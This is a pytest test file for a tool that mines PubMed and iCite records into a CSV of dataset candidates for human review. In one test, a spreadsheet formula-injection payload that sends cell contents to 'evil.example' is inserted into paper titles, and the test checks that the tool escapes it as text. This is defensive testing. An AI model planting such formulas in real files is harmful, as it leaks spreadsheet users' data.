"""radget catalog mine: candidates from recorded PubMed and iCite answers, links, and the hand-off to promote."""

import codecs
import csv
import json
import xml.etree.ElementTree as ET
from pathlib import Path

import pytest

import radget
from radget import cli, registry
from radget.curation import catalog_mining, pubmed
from radget.discovery import catalog
from radget.errors import RadgetError
from tests.http_fakes import FakeHTTP

FIXTURES = Path(__file__).resolve().parent / "fixtures" / "pubmed"
GITHUB_LINK = "https://github.com/BUAALGH/FFL-MPI-Data"
KEY = "made-up-key-for-the-test"
# Filled in by a person: what the upstream pipeline asks a language model for.
REVIEWER = ("name", "num_images", "num_patients", "modalities", "body_regions", "additional_data")
REVIEWER += ("dataset_is_available", "verified", "Comments")


def test_links_an_abstract_names():
    text = (
        "Data: https://example.org/data/set_1. Code (www.example.com/code), DOI 10.5281/zenodo.123. "
        "Paper doi 10.1000/own-paper; see https://doi.org/10.7937/abc-123, syn12345678 and GSE103584."
    )
    assert catalog_mining.links(text, own_doi="10.1000/OWN-PAPER") == [
        "https://example.org/data/set_1",
        "https://www.example.com/code",
        "https://doi.org/10.7937/abc-123",
        "https://doi.org/10.5281/zenodo.123",
        "https://www.synapse.org/Synapse:syn12345678",
        "https://www.ncbi.nlm.nih.gov/geo/query/acc.cgi?acc=GSE103584",
    ]
    assert catalog_mining.links("no links here") == []


def pubmed_fake(monkeypatch):
    """E-utilities and iCite answering with the recorded answers; the GitHub link refuses HEAD but answers GET."""
    fake = FakeHTTP().install(monkeypatch)
    monkeypatch.setattr("time.sleep", lambda _: None)

    def get(url, params, headers):
        if url == f"{pubmed.EUTILS}/esearch.fcgi":
            return json.loads((FIXTURES / "esearch.json").read_text(encoding="utf-8"))
        assert url == pubmed.ICITE
        return json.loads((FIXTURES / "icite.json").read_text(encoding="utf-8"))

    def text(url, params):
        assert url == f"{pubmed.EUTILS}/efetch.fcgi" and params["retmode"] == "xml"
        root = ET.fromstring((FIXTURES / "efetch.xml").read_text(encoding="utf-8"))
        for article in root.findall(
            "PubmedArticle"
        ):  # PubMed answers with the papers asked for only
            if article.findtext("MedlineCitation/PMID") not in params["id"].split(","):
                root.remove(article)
        return ET.tostring(root, encoding="unicode")

    fake.get, fake.text = get, text
    fake.statuses[GITHUB_LINK] = {"HEAD": 405, "GET": 200}
    return fake


def read_review(path):
    with open(path, newline="", encoding="utf-8-sig") as fh:
        reader = csv.DictReader(fh)
        return reader.fieldnames, list(reader)


def test_mine_writes_new_cited_papers_for_review_and_never_the_catalog(bundle, monkeypatch):
    fake = pubmed_fake(monkeypatch)
    monkeypatch.setenv(pubmed.KEY_VAR, KEY)
    before = {p: p.read_bytes() for p in bundle.iterdir()}
    review = bundle / "review" / "candidates.csv"
    r = radget.catalog_mine(review, mindate="2019", verbose=False)

    assert {p: p.read_bytes() for p in bundle.iterdir() if p.is_file()} == before
    assert r["matched"] == r["returned"] == 5 and r["in_catalog"] == 1 and r["below_citations"] == 1
    assert (
        r["candidates"] == 3
        and r["with_link"] == 1
        and r["links_working"] == 1
        and r["links_not_working"] == 0
    )
    assert r["ncbi_api_key"] is True and r["catalog_commit"] == catalog.lock()["commit"]
    assert r["query"] == pubmed.QUERY and r["min_citations"] == 25 and r["grace_years"] == 1
    assert r["mindate"] == "2019" and r["maxdate"] == fake.calls[0][2]["maxdate"] == r[
        "created_utc"
    ][:10].replace("-", "/")

    icite = next(c for c in fake.calls if c[1] == pubmed.ICITE)
    assert sorted(icite[2]["pmids"].split(",")) == ["34285240", "34836950", "42978367", "43015310"]
    efetch = next(c for c in fake.calls if c[0] == "TEXT")
    assert sorted(efetch[2]["id"].split(",")) == ["34285240", "42978367", "43015310"]
    assert (
        efetch[2]["tool"] == "radget" and efetch[2]["api_key"] == KEY and "email" not in efetch[2]
    )

    fields, rows = read_review(review)
    assert tuple(fields) == (*catalog.COLUMNS, *catalog_mining.REVIEW_COLUMNS)
    assert review.read_bytes().startswith(
        codecs.BOM_UTF8
    )  # so that a spreadsheet reads it as UTF-8
    assert [(row["pmid"], row["paper_citation_count"]) for row in rows] == [
        ("34285240", "33"),
        ("42978367", ""),
        ("43015310", ""),
    ]
    for row in rows:
        assert all(row[c] == "" for c in REVIEWER), row["pmid"]
        assert (
            row["paper_title"]
            and row["paper_link"].startswith("https://doi.org/10.")
            and row["abstract"]
        )
        assert row["date_added"] == r["created_utc"] and row["pubmed_matches"].startswith("[[")
    mpi = rows[1]
    assert (
        mpi["dataset_link"] == mpi["candidate_links"] == GITHUB_LINK and mpi["link_works"] == "TRUE"
    )
    assert mpi["paper_year"] == "2026" and mpi["radget_source"] == ""
    assert rows[0]["dataset_link"] == rows[0]["link_works"] == ""

    record = review.with_suffix(".json")
    assert json.loads(record.read_text()) == r and r["provenance"] == str(record)
    assert KEY not in review.read_text() and KEY not in record.read_text()

    with pytest.raises(RadgetError, match="does not overwrite"):
        radget.catalog_mine(review, verbose=False)
    with pytest.raises(RadgetError, match="CSV file"):
        radget.catalog_mine(bundle / "candidates.tsv", verbose=False)


def test_a_link_to_a_host_that_is_not_public_is_not_asked(bundle, monkeypatch):
    fake = pubmed_fake(monkeypatch)
    fake.not_public.add(GITHUB_LINK)
    review = bundle / "c.csv"
    r = radget.catalog_mine(review, verbose=False)
    assert r["with_link"] == 1 and r["links_working"] == r["links_not_working"] == 0
    assert not [c for c in fake.calls if c[0] == "STATUS"]
    assert [row["link_works"] for row in read_review(review)[1] if row["dataset_link"]] == [""]


def test_without_link_checks_no_link_is_asked(bundle, monkeypatch):
    fake = pubmed_fake(monkeypatch)
    monkeypatch.delenv(pubmed.KEY_VAR, raising=False)
    r = radget.catalog_mine(bundle / "c.csv", check_links=False, min_citations=40, verbose=False)
    assert r["below_citations"] == 2 and r["candidates"] == 2 and r["links_working"] == 0
    assert not [c for c in fake.calls if c[0] == "STATUS"]
    assert r["ncbi_api_key"] is False and "api_key" not in fake.calls[0][2]


def test_reviewed_candidates_reach_search_through_promote(bundle, monkeypatch):
    pubmed_fake(monkeypatch)
    review = bundle / "candidates.csv"
    radget.catalog_mine(review, verbose=False)
    fields, rows = read_review(review)
    rows[1] |= {
        "verified": "1",
        "name": "FFL-MPI",
        "modalities": "",
        "dataset_is_available": "TRUE",
    }
    with open(review, "w", encoding="utf-8", newline="") as fh:
        w = csv.DictWriter(fh, fieldnames=fields, lineterminator="\n")
        w.writeheader()
        w.writerows(rows)
    result = radget.catalog_promote(review, execute=True, verbose=False)
    assert result["to_add"] == [{"name": "FFL-MPI", "pmid": 42978367}] and result["pending"] == 2
    hit = catalog.search(registry.load(), ["magnetic particle"], verified=True)
    assert [(h["name"], h["catalog"], h["dataset_link"]) for h in hit] == [
        ("FFL-MPI", "radget", GITHUB_LINK)
    ]


def test_a_cell_a_spreadsheet_would_run_as_a_formula_is_written_as_text(bundle, monkeypatch):
    fake = pubmed_fake(monkeypatch)
    title, recorded = '=HYPERLINK("https://evil.example/?"&A1,"open")', fake.text

    def text(url, params):
        root = ET.fromstring(recorded(url, params))
        for article in root.iter("Article"):
            article.find("ArticleTitle").text = f"{title} {article.findtext('ELocationID')}"
            article.find("Abstract/AbstractText").text = "@SUM(A1) of a dataset"
        return ET.tostring(root, encoding="unicode")

    fake.text = text
    review = bundle / "candidates.csv"
    radget.catalog_mine(review, verbose=False)
    fields, rows = read_review(review)
    assert rows and all(
        r["paper_title"].startswith("'=") and r["abstract"].startswith("'@") for r in rows
    )
    rows[1] |= {
        "verified": "1",
        "name": "-1 to +1 set",
        "dataset_is_available": "TRUE",
    }  # a person's own cell
    rows[2] |= {"verified": "0"}
    with open(review, "w", encoding="utf-8", newline="") as fh:
        w = csv.DictWriter(fh, fieldnames=fields)
        w.writeheader()
        w.writerows(rows)
    result = radget.catalog_promote(review, execute=True, verbose=False)
    assert [r["name"] for r in result["to_add"]] == ["-1 to +1 set"] and result["problems"] == []
    added = read_review(catalog.ADDITIONS)[1][-1]
    assert (
        added["paper_title"].startswith(title) and added["name"] == "-1 to +1 set"
    )  # as PubMed has it
    assert read_review(catalog.REJECTED)[1][-1]["paper_title"].startswith(title)


@pytest.mark.parametrize(
    "cell", ["=1+1", "+1", "-1", "@x", "\t=1", "\r=1", "'=1", "''-1", "'quoted'", "plain", ""]
)
def test_a_review_cell_reads_back_as_it_was_written(cell):
    written = catalog.as_text(cell)
    assert (
        not written.startswith(("=", "+", "-", "@", "\t", "\r"))
        and catalog.as_written(written) == cell
    )
    assert (written == cell) is (cell in ("'quoted'", "plain", ""))


def test_an_empty_search_writes_a_review_file_with_only_the_header(bundle, monkeypatch):
    fake = pubmed_fake(monkeypatch)
    fake.get = lambda url, params, headers: (
        {"esearchresult": {"count": "0", "idlist": []}} if "esearch" in url else {"data": []}
    )
    r = radget.catalog_mine(bundle / "none.csv", verbose=False)
    assert r["candidates"] == 0
    assert read_review(bundle / "none.csv") == (
        [*catalog.COLUMNS, *catalog_mining.REVIEW_COLUMNS],
        [],
    )


def test_mine_takes_its_options_by_name(tmp_path):
    """Three of them are adjacent whole numbers: by position, a swap would go unnoticed."""
    with pytest.raises(TypeError):
        catalog_mining.mine(tmp_path / "c.csv", None, None, None, 25, 1)  # type: ignore[misc]


def test_papers_without_an_abstract_are_left_out_as_upstream_leaves_them_out(bundle, monkeypatch):
    fake = pubmed_fake(monkeypatch)
    recorded = fake.text

    def without_abstract(url, params):
        root = ET.fromstring(recorded(url, params))
        for article in root.findall("PubmedArticle"):
            if article.findtext("MedlineCitation/PMID") == "43015310":
                parent = article.find("MedlineCitation/Article")
                parent.remove(parent.find("Abstract"))
        return ET.tostring(root, encoding="unicode")

    fake.text = without_abstract
    r = radget.catalog_mine(bundle / "c.csv", check_links=False, verbose=False)
    assert (
        r["no_title_or_abstract"] == 1 and r["candidates"] == 2 and r["same_title_in_catalog"] == 0
    )
    assert "43015310" not in [row["pmid"] for row in read_review(bundle / "c.csv")[1]]


def test_a_paper_rejected_before_is_not_proposed_again(bundle, monkeypatch):
    pubmed_fake(monkeypatch)
    catalog.REJECTED.write_text(
        "pmid,paper_title,reason,date_rejected\n34285240,A title,not a dataset,2026\n"
    )
    r = radget.catalog_mine(bundle / "c.csv", check_links=False, verbose=False)
    assert r["rejected_before"] == 1 and r["in_catalog"] == 1 and r["candidates"] == 2
    assert "34285240" not in [row["pmid"] for row in read_review(bundle / "c.csv")[1]]


@pytest.mark.parametrize(
    "args",
    [
        ("--limit", "0"),
        ("--limit", "-5"),
        ("-w", "0"),
        ("--min-citations", "-1"),
        ("--grace-years", "-1"),
        ("--limit", "x"),
    ],
)
def test_counts_below_their_least_are_refused_on_the_command_line(args, capsys):
    with pytest.raises(SystemExit):
        cli.build_parser().parse_args(["catalog", "mine", "c.csv", *args])
    assert args[0] in capsys.readouterr().err


@pytest.mark.parametrize(
    "kwargs",
    [{"limit": 0}, {"limit": -5}, {"workers": 0}, {"min_citations": -1}, {"grace_years": -1}],
)
def test_counts_below_their_least_are_refused_in_python(bundle, kwargs):
    with pytest.raises(RadgetError, match="or more"):
        catalog_mining.mine(bundle / "c.csv", **kwargs)
    assert not (bundle / "c.csv").exists()
